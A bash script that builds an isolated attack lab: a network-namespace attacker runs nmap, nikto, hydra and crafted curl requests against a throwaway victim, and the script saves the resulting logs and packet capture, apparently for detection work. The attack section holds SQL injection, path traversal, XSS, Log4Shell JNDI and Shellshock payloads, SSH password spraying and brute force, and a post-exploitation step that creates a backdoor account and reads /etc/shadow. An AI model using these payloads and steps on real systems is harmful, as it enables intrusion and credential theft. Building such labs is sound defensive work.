#!/bin/bash
# Watchtower attack lab: run real attack tools against a throwaway victim and keep the logs and the packets.
#
#   sudo bash lab/attack-lab.sh OUT_DIR
#
# Needs Linux (tested on Ubuntu 20.04 in WSL2) with: nmap hydra nikto nginx openssh-server sshpass tcpdump.
# Everything is isolated and removed at the end:
#   - a network namespace "wt-attacker" holds the attacker, 203.0.113.66 (RFC 5737 documentation address)
#   - the victim, 10.99.0.10, is a veth interface in the main namespace, with its own sshd and nginx instances
#     bound to that address only (the system's own sshd and nginx are not touched)
#   - a temporary account "webadmin" with a weak password, and a sudoers rule for it
# Outputs: auth.log (journal export in syslog format, UTC), access.log (nginx combined), lab.pcap (tcpdump, 512 B
# snaplen) and story.txt (what was run, with UTC times). The host name in auth.log is replaced with "web01".
set -euo pipefail

OUT=${1:?usage: attack-lab.sh OUT_DIR}
[ "$(id -u)" = 0 ] || { echo "run as root" >&2; exit 1; }
for t in nmap hydra nikto nginx sshpass tcpdump journalctl /usr/sbin/sshd; do
    command -v "$t" >/dev/null || { echo "missing: $t" >&2; exit 1; }
done
mkdir -p "$OUT"
OUT=$(cd "$OUT" && pwd)
LAB=$(mktemp -d /tmp/wt-lab.XXXXXX)
chmod 755 "$LAB"   # nginx workers (www-data) must read the web root
NS=wt-attacker VIC=10.99.0.10 ATT=203.0.113.66 USER_NAME=webadmin USER_PW='Winter2026!'
A() { ip netns exec "$NS" "$@"; }
step() { echo "$(date -u '+%Y-%m-%d %H:%M:%S') UTC  $*" | tee -a "$OUT/story.txt"; }

cleanup() {
    set +e
    for p in "$LAB"/*.pid; do [ -f "$p" ] && kill "$(cat "$p")" 2>/dev/null; done
    [ -n "${TCPDUMP:-}" ] && kill "$TCPDUMP" 2>/dev/null && wait "$TCPDUMP" 2>/dev/null
    ip netns del "$NS" 2>/dev/null
    ip link del wt-vic 2>/dev/null
    rm -f /etc/sudoers.d/wt-lab
    for u in "$USER_NAME" sysupdate; do
        id "$u" >/dev/null 2>&1 || continue
        loginctl terminate-user "$u" 2>/dev/null   # systemd keeps a user session that blocks userdel
        pkill -u "$u" 2>/dev/null
        sleep 1
        userdel -r "$u" 2>/dev/null
        id "$u" >/dev/null 2>&1 && echo "WARNING: could not remove lab account $u" >&2
    done
    rm -rf "$LAB"
}
trap cleanup EXIT

# ---- network: attacker namespace <-> victim veth --------------------------------------------------------
ip netns add "$NS"
ip link add wt-vic type veth peer name wt-att
ip link set wt-att netns "$NS"
ip addr add "$VIC/32" dev wt-vic && ip link set wt-vic up
ip route add "$ATT/32" dev wt-vic
A ip addr add "$ATT/32" dev wt-att && A ip link set wt-att up && A ip link set lo up
A ip route add "$VIC/32" dev wt-att
A ping -c1 -W2 "$VIC" >/dev/null

# ---- victim services ---------------------------------------------------------------------------------------
useradd -m -s /bin/bash "$USER_NAME"
echo "$USER_NAME:$USER_PW" | chpasswd
echo "$USER_NAME ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/wt-lab && chmod 440 /etc/sudoers.d/wt-lab
mkdir -p /run/sshd
ssh-keygen -q -t ed25519 -N '' -f "$LAB/host_key"
cat > "$LAB/sshd_config" <<EOF
ListenAddress $VIC
HostKey $LAB/host_key
PidFile $LAB/sshd.pid
PasswordAuthentication yes
PermitRootLogin yes
MaxAuthTries 6
MaxStartups 64
UsePAM yes
SyslogFacility AUTH
EOF
/usr/sbin/sshd -f "$LAB/sshd_config"

mkdir -p "$LAB/www/admin"
echo '<h1>Falcon Freight portal</h1>' > "$LAB/www/index.html"
echo '<form>login</form>' > "$LAB/www/admin/login.html"
cat > "$LAB/nginx.conf" <<EOF
pid $LAB/nginx.pid;
error_log $LAB/error.log;
events {}
http {
    access_log $OUT/access.log combined;
    server { listen $VIC:80; root $LAB/www; }
}
EOF
nginx -c "$LAB/nginx.conf"

tcpdump -i wt-vic -s 512 -U -w "$OUT/lab.pcap" 2>/dev/null & TCPDUMP=$!
sleep 2
START=$(date +%s)
: > "$OUT/story.txt"

# ---- the attack ---------------------------------------------------------------------------------------------
step "recon: ping and SYN scan of the top 1000 ports"
A ping -c2 "$VIC" >/dev/null
A nmap -Pn -sS --top-ports 1000 -T4 "$VIC" >/dev/null
step "recon: service and version detection on 22 and 80"
A nmap -Pn -sV -p22,80 "$VIC" >/dev/null
step "web: nikto vulnerability scan (60 s)"
A nikto -h "http://$VIC/" -maxtime 60s -nointeractive >/dev/null 2>&1 || true
step "web: manual injection attempts with curl"
for path in "/admin/login.html?user=admin'%20OR%20'1'='1" "/index.html?id=1%20UNION%20SELECT%20username,password%20FROM%20users" \
            "/../../../../etc/passwd" "/search?q=<script>alert(1)</script>" "/admin/login.html?next=javascript:alert(1)"; do
    A curl -s -o /dev/null --path-as-is "http://$VIC$path"
done
# shellcheck disable=SC2016  # the payload is meant to reach the server unexpanded
A curl -s -o /dev/null -H 'User-Agent: ${jndi:ldap://203.0.113.66:1389/a}' "http://$VIC/"
A curl -s -o /dev/null -H 'User-Agent: () { :; }; /bin/bash -c "id"' "http://$VIC/cgi-bin/status"
step "ssh: password spray, one password against common accounts"
printf '%s\n' admin administrator oracle postgres ubuntu test guest deploy > "$LAB/users.txt"
A hydra -L "$LAB/users.txt" -p 'Spring2026!' -t 4 "ssh://$VIC" >/dev/null 2>&1 || true
step "ssh: brute force of webadmin (the 24th password is right)"
printf '%s\n' 123456 password 12345678 qwerty letmein welcome monkey dragon master sunshine princess football \
    shadow superman trustno1 iloveyou admin123 passw0rd baseball abc123 Password1 Welcome1 Summer2026! "$USER_PW" \
    > "$LAB/passwords.txt"
A hydra -l "$USER_NAME" -P "$LAB/passwords.txt" -t 4 -f "ssh://$VIC" >/dev/null 2>&1 || true
step "ssh: root login attempts"
A hydra -l root -P "$LAB/passwords.txt" -t 4 "ssh://$VIC" >/dev/null 2>&1 || true
step "post-exploitation: log in as webadmin, sudo to a root shell, create a backdoor account"
A sshpass -p "$USER_PW" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
    "$USER_NAME@$VIC" "id; sudo -n /bin/bash -c 'id'; sudo -n useradd -m -s /bin/bash sysupdate; sudo -n cat /etc/shadow > /dev/null"
sleep 3
step "done"

# ---- collect ----------------------------------------------------------------------------------------------------
kill "$TCPDUMP"
wait "$TCPDUMP" 2>/dev/null || true
TCPDUMP=
journalctl --since "@$START" --utc -o short --no-hostname -t sshd -t sudo -t useradd \
    | grep -v '^-- ' | sed -E 's/^([A-Z][a-z]{2} [ 0-9]{2} [0-9:]{8}) /\1 web01 /' > "$OUT/auth.log"
chmod 644 "$OUT"/*
echo "auth.log $(wc -l < "$OUT/auth.log") lines, access.log $(wc -l < "$OUT/access.log") lines, lab.pcap $(stat -c %s "$OUT/lab.pcap") bytes"
